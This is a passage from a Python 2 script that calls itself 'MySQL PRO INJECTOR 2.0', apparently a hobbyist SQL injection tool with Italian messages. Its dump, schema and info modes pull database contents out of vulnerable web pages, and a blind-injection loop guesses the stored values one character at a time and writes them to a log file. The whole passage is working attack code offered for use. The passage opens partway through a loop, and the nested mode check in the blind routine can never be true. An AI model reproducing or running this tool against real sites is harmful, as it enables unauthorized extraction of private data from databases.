                                                        print '\n\n>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'  ;file.write( '\n>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>\n>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>' )  
                                                        print "["+str(num+1)+"] Row >>>",;file.write("\n["+str(num+1)+"] ",)
                                                        print '\n>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'  ;file.write( '\n>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>' )  
                                                else:
                                                        print;file.write("\n")
                                                for ddata in match:
                                                        if ddata == "":
                                                                ddata = ""
                                                        sys.stdout.write("[#] %s \n------------------------------------------\n" %  (ddata))
                                                        file.write("[#] %s \n------------------------------------------\n" % ddata)

                                                        sys.stdout.flush()
                                                table_num+=1
                                else:
                                        if mode == "--dump":
                                                table_num+=1
                                                sys.stdout.write("\n[%s] No data" % (num))
                                                file.write("\n[%s] No data" % (num))
                                        break
                                num+=1
                        except (KeyboardInterrupt, SystemExit):
                                raise
                        except:
                                pass


if mode == "--test-tblind":
        if mode == "--schema" or mode == "--dbs" or mode == "--dump" or mode == "--info":
                lower_bound = 0
                upper_bound = 127
                print
                for data_row in range(int(num), row_value):
                        sys.stdout.write("[%s]: " % (lim_num))
                        file.write("\n[%s]: " % (lim_num))
                        sys.stdout.flush()
                        value = chr(upper_bound)
                        while value != chr(0):
                                if mode == "--info":	
                                        Guess_URL = line_URL + str(let_pos)+",1))"
                                else:
                                        Guess_URL = line_URL + str(lim_num) +",1),"+str(let_pos)+",1))"
                                value = chr(GuessValue(Guess_URL))
                                sys.stdout.write("%s" % (value))
                                file.write(value)
                                sys.stdout.flush()
                                let_pos+=1
                        print
                        lim_num = int(lim_num) + 1
                        let_pos = 1
                        data_row+=1




print "\n\n[-] Richieste Totali all'URL:",gets;file.write("\n[-] Richieste Totali all'URL: "+str(gets))
print "[-] Chiusura Tool :D Arrivederci\n";file.write("\n[-] Chiusura Tool :D Arrivederci\n")


print '\t>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'
print '\t>>                    MySQL PRO INJECTOR 2.0                      >>'   
print '\t>>  ------------------------------------------------------------  >>'
print '\t>>                           Coded by FishXlab                    >>'
print '\t>>  ------------------------------------------------------------  >>'
print '\t>>                 [-]--- Job Finished --- [-]                    >>'
print '\t>>  ------------------------------------------------------------  >>'
print '\t>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>>'
file.close()

